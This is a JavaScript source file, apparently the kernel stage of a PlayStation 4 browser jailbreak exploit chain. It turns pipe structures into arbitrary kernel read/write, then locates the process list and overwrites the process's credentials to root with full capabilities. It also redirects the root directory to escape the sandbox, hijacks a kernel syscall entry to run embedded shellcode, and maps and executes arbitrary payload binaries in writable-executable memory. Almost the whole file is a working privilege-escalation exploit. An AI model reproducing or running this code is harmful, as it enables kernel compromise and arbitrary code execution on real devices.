//#region Constants
const PAGE_SIZE = 0x4000;

const F_SETFL = 4;
const O_NONBLOCK = 4;
const FIOSETOWN = 0x8004667c;

const AF_INET = 2;

const IPPROTO_IPV6 = 41;

const IPV6_RTHDR = 51;

const RTP = 0x100;
const RTP_SET = 1;
const CPU_WHICH_TID = 1;
const CPU_LEVEL_WHICH = 3;
const RTP_PRIO_REALTIME = 2;

const PROT_READ = 1;
const PROT_WRITE = 2;
const PROT_EXEC = 4;
const MAP_SHARED = 1;
const MAP_PRIVATE = 2;
const MAP_FIXED = 0x10;
const MAP_ANONYMOUS = 0x1000;

const SYSCORE_AUTHID = new BInt('0x4800000000000007');
const MAIN_CORE = 7;

const k_proc_pid = 0xb0;
const k_pipe_sigio = 0xd0;
const k_filedesc_sizeof = 8;
const k_filedesc_fdt_ofiles = 0;
const k_in6p_outputopts = 0x118;
const k_ip6po_rthdr = 0x68;
const k_ip6po_tclass = 0xb0;

const master_pipe = new Array(2);
const victim_pipe = new Array(2);

let spray_rthdr0_len = undefined;
let spray_rthdr0_addr = undefined;
let leak_rthdr0_addr = undefined;

let fdt_ofiles = undefined;
let allproc = undefined;

let kv = undefined;

fn.pthread_create = new NativeFunction(webkit_base.add(constants.wk_pthread_create), 'number');
fn.pthread_join = new NativeFunction(webkit_base.add(constants.wk_pthread_join), 'number');

fn.read = new NativeFunction(0x3, 'bint');
fn.write = new NativeFunction(0x4, 'bint');
fn.open = new NativeFunction(0x5, 'number');
fn.close = new NativeFunction(0x6, 'number');
fn.setuid = new NativeFunction(0x17, 'number');
fn.ioctl = new NativeFunction(0x36, 'number');
fn.munmap = new NativeFunction(0x49, 'number');
fn.mprotect = new NativeFunction(0x4a, 'number');
fn.madvise = new NativeFunction(0x4b, 'number');
fn.fcntl = new NativeFunction(0x5c, 'number');
fn.socket = new NativeFunction(0x61, 'number');
fn.socketpair = new NativeFunction(0x87, 'number');
fn.setsockopt = new NativeFunction(0x69, 'number');
fn.getsockopt = new NativeFunction(0x76, 'number');
fn.sysctl = new NativeFunction(0xca, 'number');
fn.sched_yield = new NativeFunction(0x14b, 'number');
fn.rtprio_thread = new NativeFunction(0x1d2, 'number');
fn.cpuset_setaffinity = new NativeFunction(0x1e8, 'number');
fn.mmap = new NativeFunction(0x1dd, 'bint');
fn.mname = new NativeFunction(0x24c, 'number');
fn.jitshm_create = new NativeFunction(0x215, 'number');
fn.kexec = new NativeFunction(0x295, 'number');
//#endregion
//#region Classes
class KernelView extends DataView {
  constructor(master_pipe, victim_pipe) {
    super(new ArrayBuffer(8));

    if (!Array.isArray(master_pipe) || master_pipe.length !== 2) {
      throw new Error('pipe should have 2 fds for r/w');
    }

    if (!Array.isArray(victim_pipe) || victim_pipe.length !== 2) {
      throw new Error('pipe should have 2 fds for r/w');
    }

    this.master_pipe = master_pipe.slice();
    this.victim_pipe = victim_pipe.slice();

    if (fn.fcntl.invoke(this.master_pipe[0], F_SETFL, O_NONBLOCK) === -1) {
      throw new SyscallError(`Unable to fcntl fd ${this.master_pipe[0]}`);
    }

    if (fn.fcntl.invoke(this.master_pipe[1], F_SETFL, O_NONBLOCK) === -1) {
      throw new SyscallError(`Unable to fcntl fd ${this.master_pipe[1]}`);
    }

    if (fn.fcntl.invoke(this.victim_pipe[0], F_SETFL, O_NONBLOCK) === -1) {
      throw new SyscallError(`Unable to fcntl fd ${this.victim_pipe[0]}`);
    }

    if (fn.fcntl.invoke(this.victim_pipe[1], F_SETFL, O_NONBLOCK) === -1) {
      throw new SyscallError(`Unable to fcntl fd ${this.victim_pipe[1]}`);
    }

    this.pipe_buf = pipebuf.new();
    this.pipe_buf.size = PAGE_SIZE;
  }

  free() {
    mem.free(this.pipe_buf.addr);
  }

  get dv_backing() {
    return this.buffer.data();
  }

  get pipe_backing() {
    return this.pipe_buf.buffer;
  }

  set pipe_backing(addr) {
    if (addr.eq(0)) {
      throw new Error('Empty addr !!');
    }

    this.pipe_buf.buffer = addr;
  }

  get pipe_count() {
    return this.pipe_buf.cnt;
  }

  set pipe_count(count) {
    if (count < 0 && count > 0xffffffff) {
      throw new RangeError(`count ${count} out of range !!`);
    }

    this.pipe_buf.cnt = count;
  }

  flush() {
    if (fn.write.invoke(this.master_pipe[1], this.pipe_buf.addr, pipebuf.sizeof).eq(-1)) {
      throw new SyscallError(`Unable to write to fd ${this.master_pipe[1]} !!`);
    }

    if (fn.read.invoke(this.master_pipe[0], this.pipe_buf.addr, pipebuf.sizeof).eq(-1)) {
      throw new SyscallError(`Unable to read from fd ${this.master_pipe[0]} !!`);
    }
  }

  kread(dst, src, size) {
    this.pipe_backing = src;
    this.pipe_count = size;
    this.flush();

    const n = fn.read.invoke(this.victim_pipe[0], dst, size);
    if (n.eq(-1)) {
      throw new SyscallError(`Unable to read from fd ${this.victim_pipe[0]} !!`);
    }

    return n;
  }

  kwrite(dst, src, size) {
    this.pipe_backing = dst;
    this.pipe_count = size;
    this.flush();

    const n = fn.write.invoke(this.victim_pipe[1], src, size);
    if (n.eq(-1)) {
      throw new SyscallError(`Unable to write to fd ${this.victim_pipe[1]} !!`);
    }

    return n;
  }

  getFloat32(byteOffset, littleEndian = false) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 4);

    return super.getFloat32(0, littleEndian);
  }

  getFloat64(byteOffset, littleEndian = false) {
    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 8);

    return super.getFloat64(0, littleEndian);
  }

  getInt8(byteOffset) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 1);

    return super.getInt8(0);
  }

  getInt16(byteOffset, littleEndian = false) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 2);

    return super.getInt16(0, littleEndian);
  }

  getInt32(byteOffset, littleEndian = false) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 4);

    return super.getInt32(0, littleEndian);
  }

  getUint8(byteOffset) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 1);

    return super.getUint8(0);
  }

  getUint16(byteOffset, littleEndian = false) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 2);

    return super.getUint16(0, littleEndian);
  }

  getUint32(byteOffset, littleEndian = false) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 4);

    return super.getUint32(0, littleEndian);
  }

  getBInt(byteOffset, littleEndian = false) {
    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 8);

    return super.getBInt(0, littleEndian);
  }

  setFloat32(byteOffset, value, littleEndian = false) {
    super.setBInt(0, 0, true);
    super.setFloat32(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 4);
  }

  setFloat64(byteOffset, value, littleEndian = false) {
    super.setFloat64(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 8);
  }

  setInt8(byteOffset, value) {
    super.setBInt(0, 0, true);
    super.setInt8(0, value);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 1);
  }

  setInt16(byteOffset, value, littleEndian = false) {
    super.setBInt(0, 0, true);
    super.setInt16(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 2);
  }

  setInt32(byteOffset, value, littleEndian = false) {
    super.setBInt(0, 0, true);
    super.setInt32(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 4);
  }

  setUint8(byteOffset, value) {
    super.setBInt(0, 0, true);
    super.setUint8(0, value);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 1);
  }

  setUint16(byteOffset, value, littleEndian = false) {
    super.setBInt(0, 0, true);
    super.setUint16(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 2);
  }

  setUint32(byteOffset, value, littleEndian = false) {
    super.setBInt(0, 0, true);
    super.setUint32(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 4);
  }

  setBInt(byteOffset, value, littleEndian = false) {
    super.setBInt(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 8);
  }
}
//#endregion
//#region Functions
function pin_to_core(core) {
  const mask = cpuset.new();

  mask.bits0 = 1 << core;

  if (fn.cpuset_setaffinity.invoke(CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, cpuset.sizeof, mask.addr) === -1) {
    throw new SyscallError(`Unable to setaffinity to core ${core}`);
  }

  mem.free(mask.addr);
}

function set_rtprio(value) {
  const prio = rtprio.new();

  prio.type = RTP_PRIO_REALTIME;
  prio.prio = value;

  if (fn.rtprio_thread.invoke(RTP_SET, 0, prio.addr) === -1) {
    throw new SyscallError(`Unable to set priority to ${value}`);
  }

  mem.free(prio.addr);
}

function make_pipe() {
  const pair_addr = mem.alloc(8);

  if (!fn.hasOwnProperty('pipe')) {
    fn.pipe = new NativeFunction(0x2a, 'number');
  }

  if (fn.pipe.invoke(pair_addr) === -1) {
    throw new SyscallError('Unable to create pipe !!');
  }

  const rp = arw.view(pair_addr).getInt32(0, true);
  const wp = arw.view(pair_addr).getInt32(4, true);

  mem.free(pair_addr);

  return [rp, wp];
}

function make_karw_pipe() {
  [master_pipe[0], master_pipe[1]] = make_pipe();
  [victim_pipe[0], victim_pipe[1]] = make_pipe();

  logger.debug(`master_pipe: ${master_pipe}`);
  logger.debug(`victim_pipe: ${victim_pipe}`);
}

function kview(addr) {
  if (kv === undefined) {
    throw new Error('Empty kv !!');
  }

  if (kv.pipe_backing !== addr) {
    kv.pipe_backing = addr;
  }

  return kv;
}

function fget(fd) {
  return kview(fdt_ofiles).getBInt(fd * k_filedesc_sizeof, true);
}

function fhold(fp) {
  const f_count = kview(fp).getInt32(0x28, true);
  kview(fp).setInt32(0x28, f_count + 1, true);
}

function get_in6p_outputopts(fd) {
  const fp = fget(fd);
  const f_data = kview(fp).getBInt(0, true);
  const so_pcb = kview(f_data).getBInt(0x18, true);
  return kview(so_pcb).getBInt(k_in6p_outputopts, true); // in6p_outputopts
}

function inc_karw_pipe_refcnt() {
  fhold(fget(master_pipe[0]));
  fhold(fget(master_pipe[1]));
  fhold(fget(victim_pipe[0]));
  fhold(fget(victim_pipe[1]));
}

function pfind(pid) {
  let p = kview(allproc).getBInt(0, true);
  while (p.neq(0)) {
    const p_pid = kview(p).getInt32(k_proc_pid, true);
    if (p_pid === pid) break;

    p = kview(p).getBInt(0, true); // p_list.le_next
  }

  return p;
}

function patch_proc(p, kp) {
  const p_fd = kview(p).getBInt(0x48, true);
  const kp_fd = kview(kp).getBInt(0x48, true);

  // Allow root file system access
  const root_vnode = kview(kp_fd).getBInt(0x10, true);

  kview(p_fd).setBInt(0x10, root_vnode, true); // fd_rdir
  kview(p_fd).setBInt(0x18, root_vnode, true); // fd_jdir
}

function find_all_proc() {
  if (allproc !== undefined) {
    return;
  }

  logger.info('Finding allproc...');

  const tmp_pipe = make_pipe();

  try {
    const pid = fn.getpid.invoke();
    const pid_addr = mem.alloc(4);
    arw.view(pid_addr).setInt32(0, pid, true);

    if (fn.ioctl.invoke(tmp_pipe[0], FIOSETOWN, pid_addr) === -1) {
      throw new SyscallError(`Unable to ioctl fd ${tmp_pipe[0]} !!`);
    }

    mem.free(pid_addr);

    const fp = fget(tmp_pipe[0]);
    const f_data = kview(fp).getBInt(0, true);
    const pipe_sigio = kview(f_data).getBInt(k_pipe_sigio, true);
    let p = kview(pipe_sigio).getBInt(0, true);

    const mask = new BInt('0xffffffff00000000');
    while (p.and(mask).neq(mask)) {
      p = kview(p).getBInt(8, true); // p_list.le_prev
    }

    allproc = p;
    logger.info(`allproc: ${allproc}`);
  } finally {
    for (const fd of tmp_pipe) {
      if (fd === 0) {
        continue;
      }

      if (fn.close.invoke(fd) === -1) {
        throw new SyscallError(`Unable to close fd ${fd} !!`);
      }
    }
  }
}

async function post_jailbreak() {
  const sysent_661_addr = kernel_base.add(constants.k_sysent_661);
  logger.debug(`sysent_661_addr: ${sysent_661_addr}`);

  const jmp_qword_ptr_rsi_addr = kernel_base.add(constants.k_jmp_qword_ptr_rsi);
  logger.debug(`jmp_qword_ptr_rsi_addr: ${jmp_qword_ptr_rsi_addr}`);

  const sy_narg = kview(sysent_661_addr).getUint32(0, true);
  const sy_call = kview(sysent_661_addr).getBInt(8, true);
  const sy_thrcnt = kview(sysent_661_addr).getUint32(0x2c, true);

  logger.debug(`sy_narg: ${sy_narg}`);
  logger.debug(`sy_call: ${sy_call}`);
  logger.debug(`sy_thrcnt: ${sy_thrcnt}`);

  kview(sysent_661_addr).setUint32(0, 2, true);
  kview(sysent_661_addr).setBInt(8, jmp_qword_ptr_rsi_addr, true);
  kview(sysent_661_addr).setUint32(0x2c, 1, true);

  const shellcode_u8 = Uint8Array.from(atob(constants.k_shellcode), (c) => c.charCodeAt(0));

  const size = shellcode_u8.length.alignUp(PAGE_SIZE);
  const prot = PROT_READ | PROT_WRITE | PROT_EXEC;
  const flags = MAP_SHARED | MAP_FIXED;

  const exec_fd = fn.jitshm_create.invoke(0, size, prot);
  logger.debug(`exec_fd: ${exec_fd}`);
  if (exec_fd === -1) {
    throw new SyscallError('Unablet to create JIT shared memory with rwx !!');
  }

  const mapping_addr = new BInt('0x920100000');

  if (fn.mmap.invoke(mapping_addr, size, prot, flags, exec_fd, 0).eq(-1)) {
    throw new SyscallError(`Unable to map memory with size ${size} with rwx !!`);
  }

  mem.copy(mapping_addr, shellcode_u8.buffer.data(), shellcode_u8.length);

  const ret = fn.kexec.invoke(mapping_addr);
  logger.debug(`kexec_ret: ${ret}`);
  if (ret === -1) {
    throw new SyscallError(`Unable to kexec ${mapping_addr} !!`);
  }

  kview(sysent_661_addr).setUint32(0, sy_narg, true);
  kview(sysent_661_addr).setBInt(8, sy_call, true);
  kview(sysent_661_addr).setUint32(0x2c, sy_thrcnt, true);

  await load_payload();
}

async function load_payload() {
  const payload_path = sessionStorage.getItem("payload_path");
  if (isPayloadElf(payload_path)) {
    const elfLoaderAvailable = await probeElfLoader();

    if (!elfLoaderAvailable) {
      load_bin("./includes/payloads/Bins/elfldr.bin");
    }

    await new Promise(function (resolve) { setTimeout(resolve, 2000); });
    Loadpayloadlocal(payload_path, getPayloadName(payload_path), "jailbreak");
  } else {
    load_bin();
  }
}

async function load_bin(payload) {
  const payload_path = payload ? payload : sessionStorage.getItem("payload_path");
  const bin_u8 = await load_file(payload_path);

  const size = bin_u8.length.alignUp(PAGE_SIZE);
  const prot = PROT_READ | PROT_WRITE | PROT_EXEC;
  const flags = MAP_PRIVATE | MAP_ANONYMOUS;

  const entry_addr = fn.mmap.invoke(0, size, prot, flags, -1, 0);
  logger.debug(`entry_addr: ${entry_addr}`);
  if (entry_addr.eq(-1)) {
    throw new SyscallError(`Unable to map memory with size ${size} !!`);
  }

  mem.copy(entry_addr, bin_u8.buffer.data(), bin_u8.length);

  const pthread_addr_addr = mem.alloc(8);

  if (fn.pthread_create.invoke(pthread_addr_addr, 0, entry_addr, 0)) {
    throw new Error('Unable to create bin thread !!');
  }

  const pthread_addr = arw.view(pthread_addr_addr).getBInt(0, true);
  const pthread_id = arw.view(pthread_addr).getBInt(0, true);

  logger.info(`Created bin thread with id ${pthread_id} !!`);

  const ret_addr = mem.alloc(8);

  if (fn.pthread_join.invoke(pthread_addr, ret_addr)) {
    throw new Error(`Unable to join thread ${pthread_id} !!`);
  }

  const ret = arw.view(ret_addr).getInt32(0, true);

  logger.info(`bin returned ${ret} !!`);

  mem.free(pthread_addr_addr);
}

function jailbreak() {
  logger.info('Initiate jailbreak...');

  const p = pfind(fn.getpid.invoke());
  const kp = pfind(0);

  // Patch credentials and capabilities
  const p_ucred = kview(p).getBInt(0x40, true);
  const kp_ucred = kview(kp).getBInt(0x40, true);

  const prison0 = kview(kp_ucred).getBInt(0x30, true);

  kview(p_ucred).setInt32(0x04, 0, true); // cr_uid
  kview(p_ucred).setInt32(0x08, 0, true); // cr_ruid
  kview(p_ucred).setInt32(0x0c, 0, true); // cr_svuid
  kview(p_ucred).setInt32(0x10, 1, true); // cr_ngroups
  kview(p_ucred).setInt32(0x14, 0, true); // cr_rgid
  kview(p_ucred).setInt32(0x18, 0, true); // cr_svgid
  kview(p_ucred).setBInt(0x30, prison0, true); // cr_prison
  kview(p_ucred).setBInt(0x58, SYSCORE_AUTHID, true); // cr_sceAuthId
  kview(p_ucred).setBInt(0x60, -1, true); // cr_sceCaps[1]
  kview(p_ucred).setBInt(0x68, -1, true); // cr_sceCaps[0]
  kview(p_ucred).setUint8(0x83, 0x80); // cr_sceAttr[0]

  patch_proc(p, kp);

  logger.info('Achieved jailbreak !!');
}
async function exploit() {
  await load_script('src/cssfontface-afterglow-6xx/ps4/afterglow.js');
  await exploit_main();
}

function notify(msg) {
  const request = NotificationRequest.new();

  const u8 = new TextEncoder().encode(msg);
  request.message.set(u8);

  const fd = fn.open.invoke('/dev/notification0', 1, 0);
  if (fd < 0) {
    throw new SyscallError('Unable to open /dev/notification0 !!');
  }

  fn.write.invoke(fd, request.addr, NotificationRequest.sizeof);
  fn.close.invoke(fd);

  mem.free(request.addr);
}

async function kernel_main() {
  logger.info('===KERNEL===');

  await exploit();

  find_all_proc();

  // Avoid reapplying if already done
  if (fn.setuid.invoke(0) === -1) {
    jailbreak();

    notify('Jailbroken !!');

    await post_jailbreak();
  }else await load_payload();

  if (typeof jailbreakSuccess == "function"){
    jailbreakSuccess();
  }

  logger.info('===END===');
}
//#endregion
//#region Structs
const cpuset = new Struct('cpuset', [
  { type: 'Uint64', name: 'bits0' },
  { type: 'Uint64', name: 'bits1' },
]);

const rtprio = new Struct('rtprio', [
  { type: 'Uint16', name: 'type' },
  { type: 'Uint16', name: 'prio' },
]);

const in6_addr = new Struct('in6_addr', [{ type: 'Uint8', name: 's6_addr', count: 16 }]);

const ip6_rthdr0 = new Struct('ip6_rthdr0', [
  { type: 'Uint8', name: 'ip6r0_nxt' },
  { type: 'Uint8', name: 'ip6r0_len' },
  { type: 'Uint8', name: 'ip6r0_type' },
  { type: 'Uint8', name: 'ip6r0_segleft' },
  { type: 'Uint32', name: 'ip6r0_reserved' },
]);

const sockaddr_in = new Struct('sockaddr_in', [
  { type: 'Uint8', name: 'sin_len' },
  { type: 'Uint8', name: 'sin_family' },
  { type: 'Uint16', name: 'sin_port' },
  { type: 'Uint32', name: 'sin_addr' },
  { type: 'Uint8', name: 'sin_zero', count: 8 },
]);

const pipebuf = new Struct('pipebuf', [
  { type: 'Uint32', name: 'cnt' },
  { type: 'Uint32', name: 'in' },
  { type: 'Uint32', name: 'out' },
  { type: 'Uint32', name: 'size' },
  { type: 'Uint64', name: 'buffer' },
]);

const NotificationRequest = new Struct('NotificationRequest', [
  { type: 'Int32', name: 'type' },
  { type: 'Int32', name: 'reqId' },
  { type: 'Int32', name: 'priority' },
  { type: 'Int32', name: 'msg_id' },
  { type: 'Int32', name: 'target_id' },
  { type: 'Int32', name: 'user_id' },
  { type: 'Int32', name: 'unk1' },
  { type: 'Int32', name: 'unk2' },
  { type: 'Int32', name: 'app_id' },
  { type: 'Int32', name: 'error_num' },
  { type: 'Int32', name: 'unk3' },
  { type: 'Uint8', name: 'use_icon_image_uri' },
  { type: 'Uint8', name: 'message', count: 1024 },
  { type: 'Uint8', name: 'icon_uri', count: 1024 },
  { type: 'Uint8', name: 'unk', count: 1024 },
]);
//#endregion
